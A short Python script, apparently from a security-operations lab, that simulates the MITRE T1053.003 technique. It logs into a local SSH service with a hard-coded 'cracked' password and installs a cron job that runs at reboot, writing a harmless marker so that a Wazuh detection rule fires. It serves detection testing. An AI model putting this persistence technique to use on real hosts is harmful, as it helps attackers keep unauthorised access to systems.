"""T1053.003 — Scheduled Task/Job: Cron persistence via SSH.

Logs in with the cracked SSH credential and installs a cron job.
Wazuh rule 553 fires on cron file modification.
"""
import paramiko

TARGET_HOST = "localhost"
TARGET_PORT = 2222
TARGET_USER = "victim"
TARGET_PASS = "Password123!"

CRON_LINE = "@reboot echo ai-soc-lab-persist >> /tmp/.persist 2>/dev/null"


def run():
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(TARGET_HOST, port=TARGET_PORT, username=TARGET_USER,
              password=TARGET_PASS, timeout=5, look_for_keys=False, allow_agent=False)

    cmd = f"(crontab -l 2>/dev/null | grep -v ai-soc-lab-persist; echo '{CRON_LINE}') | crontab -"
    _, stdout, stderr = c.exec_command(cmd)
    rc = stdout.channel.recv_exit_status()
    c.close()

    if rc == 0:
        print(f"    [+] Cron persistence installed (T1053.003)")
    else:
        print(f"    [!] Cron install exit={rc}: {stderr.read().decode().strip()}")
